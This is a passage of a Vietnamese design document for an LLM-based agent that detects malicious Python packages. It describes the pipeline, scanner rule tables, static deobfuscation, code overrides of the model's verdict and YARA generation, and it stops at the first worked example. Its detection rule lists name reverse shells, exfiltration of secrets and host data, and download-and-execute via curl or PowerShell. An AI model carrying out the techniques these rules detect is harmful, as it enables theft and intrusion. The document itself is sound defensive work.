    B -->|"là kết luận"| Y["CODE: xem có cần cho LLM<br/>đọc lại mã không (sơ đồ 5)"]:::code
    B -->|"là lời gọi công cụ"| C{"CODE: đã gọi y hệt<br/>trước đó chưa?"}:::code
    C -->|"rồi"| C1["CODE: không chạy lại, nhắc LLM.<br/>Lần thứ hai: chỉ còn 1 bước để kết luận"]:::code --> A
    C -->|"chưa"| D{"CODE: công cụ có được mở<br/>ở mức này không?"}:::code
    D -->|"không"| D1["CODE: từ chối,<br/>nêu công cụ được chọn"]:::code --> A
    D -->|"có"| E{"CODE: là read_file<br/>và đã đọc đủ 3 lần?"}:::code
    E -->|"đúng"| E1["CODE: chặn, khuyên dùng<br/>máy quét hoặc kết luận"]:::code --> A
    E -->|"không"| F["CÔNG CỤ: chạy trong thư mục gói<br/>(đường dẫn ra ngoài bị chặn)"]:::tool
    F --> G["CODE: rút gọn, đánh số E,<br/>bọc trong thẻ data"]:::code
    G --> H["CODE: xét nâng mức và dừng sớm<br/>(sơ đồ 4)"]:::code
    H -->|"chưa đủ, còn bước"| A
    H -->|"hết bước"| Z
    H -->|"đủ dấu hiệu"| K["CODE: chuyển sang xem lại mã<br/>(sơ đồ 5)"]:::code
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

Công cụ đọc xong thấy gì thì đi tiếp thế nào: xem sơ đồ 4a, 4b ở mục 6.2.

### Bước 5. Bắt xem mã trước khi kết luận (code đưa, LLM trả lời)

Code lấy tối đa 3 đoạn mã đáng ngờ nhất, ghi kèm **khi nào đoạn đó chạy** và **gói tự mô tả là gì**. LLM phải trả lời ba câu:

1. Lấy hoặc gửi dữ liệu gì?
2. Gửi đi đâu, tải từ đâu?
3. Có hợp với việc gói này cần làm không?

Bước này chạy khi máy quét thấy dấu hiệu mạnh, hoặc khi LLM định kết luận mà chưa xem mã. Gói LLM nói "sạch" cũng phải xem lại nếu ở mức high, có dấu hiệu mạnh, hoặc ở mức medium mà chưa đọc file nào.

Trong đoạn mã đưa ra mà có chuỗi mã hóa (base64, hex...) thì **code tự giải** và đưa kèm nội dung, chỉ đọc chứ không chạy. LLM chỉ thấy chuỗi bị cắt ngắn nên không tự giải được.

Nếu chưa rõ, LLM được gọi thêm đúng một lần `read_file` hoặc `decode_string` (khi bước này do máy quét kích hoạt).

#### Chọn 3 đoạn mã như thế nào

Chọn từ sổ bằng chứng (E1, E2...), không ngẫu nhiên và không phải 3 mã đầu tiên. Code xếp theo thứ tự:

| Ưu tiên | Loại bằng chứng |
|---|---|
| 1 | Dấu hiệu mạnh: rule Semgrep mức ERROR, rule GuardDog thuộc nhóm mạnh |
| 2 | Bằng chứng LLM tự trích khi định kết luận |
| 3 | Rule khác của máy quét |
| 4 | Dấu hiệu nặng của triage: `exec`/`eval`, giải mã, webhook, đọc mật khẩu |
| Không lấy | Dấu hiệu chung như "có gọi mạng"; bằng chứng không có số dòng |

- File trong `tests`, `docs`, `examples` luôn xếp sau cùng, dù rule mạnh.
- Cùng ưu tiên thì lấy mã E nhỏ hơn. Hai chỗ cách nhau từ 12 dòng trở xuống trong cùng file chỉ tính một.
- **Vì sao chỉ 3:** mô hình chỉ nhớ được 8192 token mỗi gói. Mỗi đoạn tối đa 36 dòng, khoảng 1500 ký tự. Đưa hết thì tràn bộ nhớ và mô hình nhỏ dễ lạc.
- LLM vẫn nhận danh sách bằng chứng của các công cụ đã chạy (tên rule, file, dòng). Chỉ phần mã đầy đủ là giới hạn 3 đoạn.

**Code biết dấu hiệu nào mạnh bằng cách nào?** Không phải công cụ nào cũng tự ghi mức độ. Nhóm viết sẵn luật quy đổi trong code, theo tên công cụ và tên rule:

| Công cụ | Có tự ghi mức không | Code coi là mạnh khi |
|---|---|---|
| `semgrep_scan` | Có, nhóm ghi trong từng rule | Rule mức ERROR |
| `guarddog_scan` | Code không dựa vào mức nào của GuardDog, chỉ dựa vào tên rule | Tên rule nằm trong danh sách 10 rule nhóm chọn |
| `hash_lookup` | Không | OSV có mã `MAL-` đúng tên gói, hoặc từ 3 engine VirusTotal báo độc |
| Triage, `check_typosquat`, `fuzzy_similarity`, `decode_string`, `read_file` | Không | Không bao giờ được tính là mạnh |

Kết quả không có file và số dòng (OSV, VirusTotal, tên nhái, giống mẫu cũ) không vào danh sách 3 đoạn vì không có mã để mở. LLM vẫn thấy chúng trong danh sách bằng chứng.

#### Danh sách dấu hiệu mạnh và kiểm tra trên gói độc, gói sạch

Mỗi con số là số gói dính rule, trên 100 gói độc và 100 gói sạch dùng để chấm.

**GuardDog, 10 rule nhóm chọn:**

| Rule | Bắt cái gì | Gói độc | Gói sạch |
|---|---|---|---|
| `threat-setup-network-in-install` | `setup.py` gọi mạng hoặc lấy tên máy lúc cài | 15 | 0 |
| `threat-network-exfil-sysinfo` | Gửi thông tin máy ra mạng | 14 | 2 |
| `threat-runtime-obfuscation-base64exec` | Giải base64 rồi chạy | 8 | 1 |
| `threat-runtime-obfuscation-chr` | Ghép chuỗi bằng `chr()` rồi chạy | 5 | 0 |
| `threat-network-reverse-shell` | Mở shell từ xa | 4 | 0 |
| `threat-process-powershell-encoded` | PowerShell mã hóa hoặc chạy ẩn | 2 | 0 |
| `threat-network-dns-exfil` | Gửi dữ liệu qua DNS | 0 | 0 |
| `threat-process-cryptomining` | Đào tiền ảo | 0 | 0 |
| `threat-process-hooks` | Gọi công cụ hệ thống trong script cài | 0 | 0 |
| `threat-runtime-self-propagation` | Tự nhân bản lên kho gói (chỉ quét JavaScript) | 0 | 0 |

**Semgrep, 14 rule mức ERROR:**

| Rule | Bắt cái gì | Gói độc (ít nhất) | Gói sạch |
|---|---|---|---|
| `cmp198-install-hook-exec` | Lệnh cài bị ghi đè để chạy lệnh hệ thống | 15 | 0 |
| `cmp198-decoded-exec-flow` | Dữ liệu giải mã chảy vào `exec` hoặc tiến trình con | 11 | 0 |
| `cmp198-shell-download-exec` | Gọi curl, wget, PowerShell để tải file | 10 | 0 |
| `cmp198-setup-network` | `setup.py` gọi mạng | 5 | 0 |
| `cmp198-env-exfil` | Biến môi trường bị gửi ra mạng | 4 | 1 |
| `cmp198-setup-chr-obfuscation` | `setup.py` ghép chuỗi bằng `chr()` | 4 | 0 |
| `cmp198-host-info-exfil` | Tên máy, tên người dùng bị gửi ra mạng | 3 | 2 |
| `cmp198-download-exec` | Tải về rồi ghi ra đĩa hoặc chạy | 2 | 4 |
| `cmp198-install-hook-network` | Lệnh cài bị ghi đè để gọi mạng | 2 | 0 |
| `cmp198-urlretrieve-exec` | Tải bằng `urlretrieve` rồi chạy | 2 | 0 |
| `cmp198-import-time-pickle` | Nạp pickle ngay lúc import | 1 | 1 |
| `cmp198-reverse-shell` | Mở shell từ xa | 1 | 0 |
| `cmp198-exec-decoded` | `exec` trên chuỗi vừa giải mã | 0 | 0 |
| `cmp198-webhook-url` | Có webhook Discord hoặc bot Telegram | 0 | 0 |

- **Nguồn số:** gói độc do Trần Bảo quét trong VM trước đợt sửa quét nhanh ngày 29/12; gói sạch quét lại ngày 30/12, không tính file trong `tests`, `docs`, `examples`. Kết quả gói độc chỉ ghi một rule Semgrep mỗi gói và chỉ xét `setup.py`, `__init__.py`, nên số thật của Semgrep có thể cao hơn, kể cả hai rule đang ghi 0.
- **Bắt đủ không:** ít nhất 76/100 gói độc có dấu hiệu mạnh. Riêng 75 gói thêm sau là 53/75.
- **Bắt nhầm không:** 9/100 gói sạch có dấu hiệu mạnh.
- **24 gói độc còn lại không phải bị bỏ sót.** LLM vẫn thấy các bằng chứng khác và vẫn có thể kết luận độc, chỉ là không có dấu hiệu mạnh làm chỗ dựa.

**Điểm hở:** gói có hơn 3 dấu hiệu mạnh thì từ đoạn thứ tư trở đi không được xem mã. LLM xem 3 đoạn rồi nói "sạch" thì chỉ những dấu hiệu đủ mức dừng sớm, mã giấu, hoặc hành vi độc mà `static_facts` thấy ở file tự chạy mới làm code nâng kết luận (Bước 6). Rule mạnh nằm ở file không tự chạy thì vẫn có thể bị kết luận sạch.

**Sơ đồ 5. Xem lại mã trước khi kết luận**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    A["CODE: máy quét đủ dấu hiệu"]:::code --> C
    B["LLM: định kết luận<br/>khi chưa xem lại mã"]:::llm --> B1{"CODE: nói độc / nghi ngờ,<br/>hoặc mức high, hoặc có dấu hiệu mạnh?"}:::code
    B1 -->|"không"| Z
    B1 -->|"có"| C["CODE: chọn tối đa 3 chỗ,<br/>rule mạnh trước, test và docs sau cùng"]:::code
    C --> D["CODE: ghi kèm mỗi đoạn<br/>khi nào nó chạy, và gói tự mô tả là gì"]:::code
    D --> E["LLM: trả lời<br/>lấy dữ liệu gì? gửi đi đâu?<br/>có hợp việc của gói không?"]:::llm
    E -->|"còn chưa rõ, chỉ khi do máy quét kích hoạt"| F["CÔNG CỤ: thêm đúng 1 lần<br/>read_file hoặc decode_string"]:::tool
    F --> G["LLM: kết luận<br/>độc / nghi ngờ / sạch"]:::llm
    E -->|"đã rõ"| G
    G --> Z["CODE: hậu kiểm (sơ đồ 6)"]:::code
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

### Bước 6. Kết luận (LLM), rồi kiểm lại (code)

LLM trả kết luận, loại hành vi và mô tả ngắn kèm mã E. Code kiểm rồi điền phần còn lại. Chi tiết ở mục 8.

#### `static_facts`: gỡ mã giấu và tìm thêm bằng chứng

**Vì sao thêm:** chấm lại lần chạy 30/12 với đủ đáp án thì agent sót khoảng một nửa số IOC và hơn một nửa số kỹ thuật ATT&CK. Lý do chính là chúng nằm trong chuỗi mã hóa nhiều lớp, hoặc công cụ đã thấy mà báo cáo không ghi.

Công cụ này làm bốn việc, đều do code và không dùng LLM:

| Việc | Cách làm |
|---|---|
| Chọn file | Gói từ 15 file mã trở xuống thì đọc hết. Gói lớn chỉ đọc file đã có bằng chứng và file tự chạy |
| Gỡ mã giấu | Đọc cấu trúc mã rồi **tự tính lại** các phép giải quen thuộc: base64, zlib, XOR, `chr()`, đảo chuỗi... Lớp trong còn mã giấu thì gỡ tiếp |
| Tìm kỹ thuật ATT&CK | So từng dòng mã, cả trong lớp đã gỡ, với bảng mẫu. Vài kỹ thuật cần hai điều kiện: "gửi dữ liệu ra ngoài" chỉ tính khi vừa thu thập vừa gửi |
| Lấy IOC | Lấy địa chỉ, token, file mã độc thả xuống. Bỏ link tài liệu, ảnh, dịch vụ công khai, địa chỉ còn chỗ điền biến |

**Nó có chạy mã độc không? Không.** Nó không bao giờ gọi `exec`, `eval` hay `import` mã của gói. Nó chỉ tính những phép biến đổi chuỗi có trong danh sách cho phép, gặp thứ khác thì dừng. Mỗi gói có giới hạn số phép tính, dung lượng và thời gian để mẫu cố tình phá cũng không làm treo máy.

**Dấu hiệu nào được dùng để kết luận?** Mã ATT&CK chỉ nói mã *có làm* việc đó, gói sạch cũng có thể đọc tên máy. Chỉ dấu hiệu mức `manh` mới được dùng: hành vi độc nằm ở file **tự chạy** (`setup.py`, `.pth`, `__init__.py`), như gửi dữ liệu máy đi, tải về rồi chạy, mở shell từ xa, giải mã rồi `exec`. Đo trên 129 gói sạch thì không gói nào dính.

IOC của `static_facts` chỉ được ghi vào báo cáo khi kết luận là độc.

**Ghép hành vi (mới).** Khi kết luận là độc hoặc nghi ngờ, code ghép các kỹ thuật rời thành câu theo việc mã làm, mỗi việc một câu, ghi rõ file. Ví dụ `T1082` + `T1552.001` + `T1567` thành "thu thập thông tin máy và biến môi trường rồi gửi ra ngoài qua webhook Discord". Các câu này đứng cạnh câu của LLM và có `added_by: agent` để phân biệt. Khi kết luận là sạch thì phần hành vi để trống, điều LLM ghi nhận chuyển sang `unknowns`.

**Lọc IOC (mới).** Code bỏ file `.log`, link tài liệu, dịch vụ xem địa chỉ IP, số phiên bản bị nhầm thành IP, URL chỉ là phần đầu của URL khác, và token đã nằm trong URL bên cạnh.

**Sơ đồ 6. Code kiểm lại kết luận của LLM**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    A["LLM: kết luận + hành vi kèm mã E"]:::llm --> P{"CODE: LLM nói sạch hoặc nghi ngờ,<br/>gói mức medium / high?"}:::code
    P -->|"có"| P1["CODE: tự chạy Semgrep, GuardDog còn thiếu<br/>và tự giải chuỗi mã hóa trong gói"]:::code --> S
    P -->|"không"| S["CÔNG CỤ: static_facts<br/>gỡ mã giấu, tìm hành vi, IOC, ATT&CK"]:::tool
    S --> C{"CODE: LLM đã<br/>kết luận gì?"}:::code
    C -->|"sạch"| G{"CODE: có lý do<br/>để không tin không?"}:::code
    G -->|"không"| G1["Giữ: sạch"]:::code
    G -->|"có"| G2["CODE: nâng lên<br/>nghi ngờ"]:::code --> F
    C -->|"nghi ngờ"| K{"CODE: có công cụ nào<br/>thấy gì đỡ cho nghi ngờ không?"}:::code
    K -->|"không, đã quét được file mã"| K1["CODE: hạ xuống<br/>sạch, tin cậy thấp"]:::code --> H
    K -->|"có"| F{"CODE: có rule mạnh, mã giấu,<br/>hành vi độc ở file tự chạy,<br/>hoặc OSV có MAL-?"}:::code
    F -->|"có"| F1["CODE: nâng lên độc"]:::code
    F -->|"không"| F2["Giữ: nghi ngờ"]:::code
    C -->|"độc"| D{"CODE: có bằng chứng<br/>đủ vững không?"}:::code
    D -->|"không"| F
    D -->|"có"| E{"CODE: LLM tự nói<br/>hợp việc của gói?"}:::code
    E -->|"có, mà OSV/VirusTotal<br/>không xác nhận"| F
    E -->|"không"| E2["Giữ: độc"]:::code
    G1 --> H
    F1 --> H
    F2 --> H
    E2 --> H["CODE: loại mã E và địa chỉ không có thật,<br/>điền file, dòng, IOC, ATT&CK, họ"]:::code
    H --> I(["Báo cáo. Nếu là độc thì sinh YARA (sơ đồ 7)"]):::io
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

"Bằng chứng đủ vững" là có rule mạnh, có OSV/VirusTotal xác nhận, hoặc LLM trích đúng dấu hiệu cụ thể trong mã. Chỉ có "gọi mạng", "đọc file" thì chưa đủ.

**Vì sao code được sửa kết luận của LLM?** Mô hình 7B có lúc bác bỏ cả bằng chứng rõ. Code chỉ sửa theo luật cố định, có ba kiểu:

| Kiểu sửa | Điều kiện | Kết quả |
|---|---|---|
| Không cho nói "sạch" | Có một trong năm lý do: (1) rule mạnh ở mức đủ để dừng sớm; (2) gói giải mã chuỗi ẩn rồi chạy; (3) `static_facts` thấy hành vi độc ở file tự chạy; (4) mã nạp file nhị phân lạ đi kèm gói, agent không đọc được file này; (5) mức medium/high mà chưa xem đoạn mã nào | Nâng lên **nghi ngờ** |
| Nâng tiếp lên "độc" | Chỉ ba lý do đầu, vì hai lý do sau mới là "chưa biết", chưa phải bằng chứng | Nâng lên **độc** |
| Hạ "nghi ngờ" xuống "sạch" (mới) | LLM nghi ngờ nhưng không có gì đỡ: không rule mạnh, không ai báo độc, không giống mẫu độc nào, không có mã giấu, `static_facts` không thấy hành vi đáng ngờ | Hạ xuống **sạch, tin cậy thấp**, ghi lại điều LLM nghi |

Nhãn gốc của LLM vẫn được lưu ở `stats.model_verdict`, nên luôn tách được phần nào LLM đúng, phần nào code cứu. Ba kiểu sửa tắt được bằng `verdict_floor`, `verdict_promote` và `verdict_clear` trong `config.yaml`. Tắt `static_facts` cũng ở file đó.

Tác dụng đo trên 200 gói, **lần chạy 30/12 với code cũ** (chưa có `static_facts` và chưa có kiểu sửa thứ ba):

| | Gói độc: độc / nghi ngờ / sạch | Gói sạch: độc / nghi ngờ / sạch |
|---|---|---|
| LLM nói | 65 / 24 / 11 | 3 / 15 / 82 |
| Sau khi code kiểm | 82 / 14 / 4 | 5 / 14 / 81 |

Code cứu được 7 gói độc bị LLM nói sạch, đổi lại có thêm 2 gói sạch bị nói độc.

### Bước 7. Sinh luật YARA (code)

Chỉ làm khi kết luận là độc. Code dựng luật từ địa chỉ và dòng mã có thật, chỉnh tối đa 3 lần trên kho tham chiếu, rồi chấm một lần trên gói khác.

Luật được ghép từ ba loại chuỗi:

| Loại | Là gì | Điều kiện để dùng |
|---|---|---|
| `$ioc` | Tên máy chủ, webhook, token, đường dẫn file độc | Phải **có thật trong file của gói**. Đường dẫn chung như `/etc/passwd`, `.ssh/known_hosts` bị bỏ |
| `$code` | Dòng mã độc, hoặc một đoạn của khối mã giấu | Phải đủ riêng. Dòng chung như `r = subprocess.run(` bị bỏ |
| `$near` | Cụm dòng mã sát chỗ độc | Phải trùng từ 50% đến 70% cụm (90% khi luật không có hai loại trên). Chỉ lấy ở file dưới 300 dòng |

Những điểm đã sửa so với bản trước:

- **Bỏ điều kiện "có 3 lời gọi API nhạy cảm bất kỳ".** Nó bắt nhầm cả thư viện sạch như `bottle.py`.
- **Địa chỉ nằm trong lớp mã giấu thì không đưa vào luật,** vì file gốc không chứa dạng đó. Thay bằng một đoạn của chính khối mã giấu.
- **Không lấy dòng xung quanh ở file dài.** Gói giả mạo hay chép cả thư viện thật, lấy dòng ở đó thì luật bắt nhầm gói thật.
- **Ưu tiên tên máy chủ hơn địa chỉ đầy đủ.** Biến thể cùng họ hay đổi đường dẫn nhưng ít đổi máy chủ. Webhook và link trên dịch vụ dùng chung (GitHub, Discord) vẫn giữ cả link.
- **Luật phải bắt được chính gói sinh ra nó.** Không bắt được thì nới điều kiện rồi thử lại.

**Sơ đồ 7. Sinh và chấm luật YARA**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    A["CODE: lấy địa chỉ, dòng mã, cụm dòng<br/>sát chỗ có bằng chứng"]:::code --> A1{"CODE: có đủ chuỗi<br/>đặc trưng không?"}:::code
    A1 -->|"không"| X(["Bỏ qua, ghi lý do"]):::io
    A1 -->|"có"| B["CODE: ghép thành luật YARA"]:::code
    B --> C["CÔNG CỤ: yara_generate_test<br/>thử luật trên kho tham chiếu"]:::tool
    C --> D{"CODE: đạt mục tiêu,<br/>hoặc đã thử 3 lần,<br/>hoặc hết mức để chỉnh?"}:::code
    D -->|"chưa, bắt nhầm gói sạch"| E["CODE: siết điều kiện"]:::code --> B
    D -->|"chưa, sót mẫu độc"| F["CODE: nới điều kiện"]:::code --> B
    D -->|"rồi"| G["CODE: giữ luật tốt nhất"]:::code
    G --> H["CÔNG CỤ: yara_generate_test<br/>chấm 1 lần trên gói chấm"]:::tool
    H --> I(["Ghi luật, TPR và FPR vào báo cáo"]):::io
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

### Dữ liệu được lưu thế nào (ERD)

ERD (sơ đồ thực thể – quan hệ) cho biết **có những dữ liệu gì và nối với nhau ra sao**, còn thứ tự các bước thì xem sơ đồ 1 đến 7. Chương trình không dùng cơ sở dữ liệu, các bảng dưới đây là dữ liệu trong bộ nhớ, file nhật ký `.jsonl` và báo cáo JSON. Tên bảng do tao đặt cho dễ đọc. Cột cuối ghi **ai tạo ra** ô dữ liệu đó.

**Sơ đồ 9a. Dữ liệu trong một lần chạy**

```mermaid
erDiagram
    GOI ||--o{ LAN_CHAY : "được phân tích"
    LAN_CHAY ||--|| TRIAGE : "xếp mức"
    LAN_CHAY ||--|{ BUOC : "ghi nhật ký"
    LAN_CHAY ||--o{ BANG_CHUNG : "gom được"
    LAN_CHAY ||--|| BAO_CAO : "cho ra"
    GOI {
        string sha256 PK "CODE tính"
        string name "read_metadata"
        string version "read_metadata"
    }
    LAN_CHAY {
        string log_file PK "CODE đặt tên"
        int steps "CODE đếm"
        int tokens "CODE đếm"
    }
    TRIAGE {
        string level "CODE: low, medium, high"
        int score "CODE cộng điểm"
        list allowed_tools "CODE mở theo mức"
        int max_steps "CODE: 4, 8, 12"
    }
    BUOC {
        int step "CODE đánh số"
        string thought "LLM viết, CODE không kiểm"
        string action "LLM chọn, hoặc CODE tự chạy"
        json action_input "LLM điền, CODE kiểm"
        string observation_summary "CÔNG CỤ trả, CODE rút gọn"
    }
    BANG_CHUNG {
        string id PK "CODE: E1, E2..."
        string tool "công cụ tìm ra"
        string file "CÔNG CỤ báo"
        int line "CÔNG CỤ báo"
        string text "CODE đọc từ file"
        bool strong "CODE đánh dấu"
    }
```

**Sơ đồ 9b. Báo cáo nối về bằng chứng**

```mermaid
erDiagram
    BAO_CAO ||--o{ HANH_VI : "gồm"
    BAO_CAO ||--o{ IOC : "gồm"
    BAO_CAO ||--o{ ATTACK : "gồm"
    BAO_CAO ||--o| LUAT_YARA : "có nếu là độc"
    HANH_VI }o--|{ BANG_CHUNG : "phải trích"
    IOC |o--|| BANG_CHUNG : "lấy từ"
    BAO_CAO {
        string verdict "LLM kết luận, CODE có thể sửa"
        string behavior_type "LLM chọn, CODE điền nếu thiếu"
        string family_name "CODE, từ fuzzy_similarity"
        list unknowns "LLM và CODE ghi"
    }
    HANH_VI {
        string description "LLM viết"
        list evidence_ids FK "LLM trích, CODE kiểm"
    }
    IOC {
        string type "CODE điền"
        string value "CODE điền"
        string added_by "có khi CODE tự thêm"
    }
    ATTACK {
        string id "CODE tra từ rule"
        string evidence "CODE điền"
    }
    LUAT_YARA {
        string yara_rule "CODE dựng"
        float tpr "yara_generate_test đo"
        float fpr "yara_generate_test đo"
    }
```

Quan hệ quan trọng nhất là **HANH_VI phải trích BANG_CHUNG**: hành vi không nối được về mã E nào thì bị loại khỏi báo cáo.

---

## 6. Từ công cụ này sang công cụ khác

### 6.1. Mỗi lần chuyển đều đi qua 5 việc

```
Công cụ A chạy xong
   │
   ├─ (1) CODE rút gọn kết quả, đánh số bằng chứng E
   ├─ (2) CODE xem dấu hiệu có mạnh hơn không ──► nâng mức, mở thêm công cụ
   ├─ (3) CODE xem đã đủ để dừng chưa ─────────► đủ thì sang bước xem mã, không gọi thêm
   │
   ├─ (4) LLM đọc bằng chứng, chọn công cụ B, ghi lý do vào "thought"
   │
   └─ (5) CODE kiểm lựa chọn: có trong danh sách? đang mở? có gọi lặp không?
            └──► hợp lệ thì chạy công cụ B
```

### 6.2. Bảng chuyển chi tiết

**Sơ đồ 4a. Sau khi chạy hai máy quét**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    S["CÔNG CỤ: semgrep_scan"]:::tool --> S1{"CODE: có ERROR,<br/>hoặc từ 3 phát hiện?"}:::code
    S1 -->|"có"| UP1["CODE: đưa mức lên high"]:::code
    S1 -->|"không"| L
    UP1 --> S2{"CODE: ERROR có loại hành vi<br/>và nằm ở setup.py / __init__.py?"}:::code
    S2 -->|"có"| V["CODE: dừng gọi công cụ,<br/>chuyển sang xem lại mã"]:::code
    S2 -->|"không"| L
    G["CÔNG CỤ: guarddog_scan"]:::tool --> G1{"CODE: có rule trong<br/>danh sách mạnh?"}:::code
    G1 -->|"có"| UP2["CODE: đưa mức lên high"]:::code --> V
    G1 -->|"không"| G2{"CODE: từ 2 rule threat-*?"}:::code
    G2 -->|"có"| UP3["CODE: đưa mức lên high"]:::code --> L
    G2 -->|"không"| L
    L["LLM: đọc bằng chứng mới rồi tự chọn:<br/>read_file, máy quét còn lại,<br/>hash_lookup hoặc kết luận"]:::llm
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

**Sơ đồ 4b. Sau khi chạy các công cụ còn lại**

```mermaid
%%{init: {"flowchart": {"wrappingWidth": 420}}}%%
flowchart TD
    H["CÔNG CỤ: hash_lookup"]:::tool --> H1{"CODE: OSV có mã MAL-<br/>đúng tên gói này?"}:::code
    H1 -->|"không"| L
    H1 -->|"có"| H3["CODE: đưa mức lên high,<br/>tự gọi semgrep_scan nếu chưa quét"]:::code
    H3 --> H4{"CODE: có bằng chứng<br/>trong mã chưa?"}:::code
    H4 -->|"có"| V["CODE: dừng gọi công cụ,<br/>chuyển sang xem lại mã"]:::code
    H4 -->|"chưa"| H5["CODE: nhắc LLM là mới chỉ<br/>có kết quả tra cứu"]:::code --> L
    D["CÔNG CỤ: decode_string"]:::tool --> D1{"CODE: giải ra<br/>URL / IP / webhook?"}:::code
    D1 -->|"có"| UP["CODE: đưa mức lên high"]:::code --> L
    D1 -->|"không"| L
    R["CÔNG CỤ: read_file"]:::tool --> L
    T["CÔNG CỤ: check_typosquat"]:::tool --> L
    F["CÔNG CỤ: fuzzy_similarity"]:::tool --> L
    L["LLM: đọc bằng chứng mới<br/>rồi tự chọn bước tiếp"]:::llm
    classDef code fill:#dbeafe,stroke:#1d4ed8,color:#0b1f4d
    classDef llm fill:#ffedd5,stroke:#c2410c,color:#4a1a05,stroke-width:2px
    classDef tool fill:#dcfce7,stroke:#15803d,color:#06331a
    classDef io fill:#f3f4f6,stroke:#4b5563,color:#111827
```

"Code" nghĩa là luật cố định, lần nào cũng vậy. "LLM" nghĩa là mô hình tự chọn, cột cuối là lý do mình mong đợi.

| Vừa chạy | Phát hiện | Đi tiếp đâu | Ai quyết | Vì sao |
|---|---|---|---|---|
| `read_metadata` | bất kỳ | Triage | Code | Luôn làm đầu tiên, không tốn token |
| Triage | mức low | **Tự chạy** `semgrep_scan` | Code | Quét nhanh có thể bỏ sót |
| Triage | mức low, Semgrep không thấy gì | `hash_lookup`, `check_typosquat`, `read_file` hoặc kết luận | LLM | Mã ít dấu hiệu nên hỏi nguồn bên ngoài |
| Triage | có lời gọi đáng ngờ | `semgrep_scan` hoặc `guarddog_scan` | LLM | Cần xác nhận dấu hiệu thô |
| Triage | có chuỗi mã hóa | `decode_string` hoặc máy quét | LLM | Cần biết chuỗi giấu gì |
| `semgrep_scan` | có rule mức ERROR, hoặc từ 3 phát hiện | Nâng lên high | Code | Dấu hiệu mạnh hơn |
| `semgrep_scan` | mức high + ERROR có ghi loại hành vi, nằm ở `setup.py` hoặc `__init__.py` | Bước xem mã | Code | Mã đáng ngờ ở chỗ tự chạy |
| `semgrep_scan` | ERROR nằm ở file khác | `read_file` đúng dòng đó, hoặc `guarddog_scan` | LLM | Chưa rõ đoạn đó có được chạy không |
| `guarddog_scan` | một rule trong danh sách mạnh | Nâng lên high, sang bước xem mã | Code | Rule ít trúng gói sạch |
| `guarddog_scan` | từ 2 rule `threat-*` nhưng không rule nào trong danh sách mạnh | Nâng lên high, LLM chọn tiếp | Code nâng, LLM chọn | Đáng nghi hơn nhưng chưa đủ để dừng |
| `guarddog_scan` | chỉ có `capability-*` | Công cụ khác, hoặc kết luận | LLM | Chỉ nói gói *có thể* đọc file, gọi mạng |
| Máy quét | không thấy gì | `read_file`, `hash_lookup`, hoặc kết luận | LLM | Tùy còn dấu hiệu nào chưa rõ |
| `read_file` | thấy chuỗi mã hóa | `decode_string` | LLM | Đọc mã chưa đủ |
| `decode_string` | ra URL hoặc IP | Nâng lên high | Code | Giấu địa chỉ là dấu hiệu mạnh |
| `hash_lookup` | OSV có mã `MAL-` đúng tên gói | **Tự chạy** `semgrep_scan` | Code | Có người báo rồi nhưng mình vẫn phải thấy trong mã |
| `hash_lookup` | không ai báo | Công cụ khác, hoặc kết luận | LLM | Không có báo cáo không có nghĩa là sạch |
| LLM kết luận "nghi ngờ" | chưa tra `hash_lookup` | Nhắc LLM tra (nếu còn bước) | Code nhắc | Tra rồi có thể rõ hơn |
| LLM kết luận | chưa xem đoạn mã bị báo | Bước xem mã, hỏi lại một lần | Code | Chống kết luận theo tên rule |
| LLM kết luận "độc" | chưa chạy Semgrep, fuzzy | Tự chạy bổ sung | Code | Để điền ATT&CK và họ mã độc |
| LLM kết luận "sạch" hoặc "nghi ngờ", mức medium/high | chưa chạy đủ Semgrep, GuardDog | Tự chạy nốt | Code | Không cho kết luận khi chưa quét đủ |

Lưu ý: lần chạy 200 gói tắt OSV (`--no-osv`), vì mẫu độc trong bộ có thể đã nằm sẵn trên OSV và agent chỉ cần tra là ra đáp án. Vì vậy các dòng về OSV trong bảng không xảy ra ở lần chạy đó.

### 6.3. Nếu LLM chọn sai

| LLM làm gì | Code xử lý |
|---|---|
| Gọi công cụ không có trong danh sách | Từ chối, báo lỗi cho LLM |
| Gọi công cụ chưa được mở ở mức này | Từ chối, nêu các công cụ được chọn |
| Đưa đường dẫn ra ngoài thư mục gói | Chặn |
| Gọi lại công cụ cũ y hệt | Lần đầu nhắc, lần hai thì còn một bước để kết luận |
| Đọc file quá 3 lần | Chặn, bảo dùng máy quét hoặc kết luận |
| Trả JSON hỏng 2 lần liền | Dừng, yêu cầu kết luận ngắn |
| Hết bước mà chưa kết luận | Thêm một lượt chỉ để kết luận |

---

## 7. Hai ví dụ chạy thật

Phần **code và công cụ** dưới đây là chạy thật. Phần **LLM trả lời là tao viết sẵn**, vì ở đây không có Ollama. Ví dụ cho thấy hệ thống xử lý ra sao, không chứng minh Qwen sẽ trả lời như vậy.

### 7.1. Gói giả làm mã độc

